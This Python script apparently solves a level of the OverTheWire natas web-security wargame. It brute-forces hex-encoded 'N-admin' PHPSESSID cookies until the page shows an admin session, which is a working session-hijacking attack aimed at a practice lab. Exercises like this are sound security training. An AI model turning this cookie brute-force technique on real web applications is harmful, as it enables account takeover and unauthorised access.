import requests

# Function to call in main. Used so we can exit appropriately when needed.
def main():
    # URL of the natas level
    url = 'http://natas19.natas.labs.overthewire.org'
    # Username to login with.
    username = 'natas19'
    # Password of the natas19 level. Fill this in with the appropriate password.
    password = ''

    # Try to open and log in to the website.
    resp = requests.get(url, auth=(username, password))
    # Let the user know if we were able to log in to the website.
    if resp.status_code == 200:
        print("Authentication Successful!")
    else:
        print("Authentication Failed.")
        # If we didn't log in stop the program.
        return 1
    # Set the max number of PHPSESSID from the source code.
    maxSessID = 640
    
    # Loop a range of 1 to max PHPSESSID.
    for x in range(1, maxSessID + 1):
        cookieVal = "{}-admin".format(str(x))
        hexCookieVal = cookieVal.encode('utf-8').hex()
        # Create the cookie data to inject.
        sessID = 'PHPSESSID={}'.format(hexCookieVal)
        # Feedback for the user.
        print("Trying with ", sessID)
        # Set the cookie appropriately.
        header = {"Cookie": sessID}
        # Request data from the site with the new cookie.
        cookieResp = requests.get(url, auth=(username, password), headers=header)
        # If we are the admin give us the PHPSESSID number and stop the program.
        if 'You are logged in as a regular user.' not in cookieResp.text:
            # Print the PHPSESSID.
            print("Found SESSID ", hexCookieVal)
            break
    # Exit the program because we found the PHPSESSID.
    return 0

# Entry point for the program.
if __name__ == '__main__':
    # Call main.
    main()

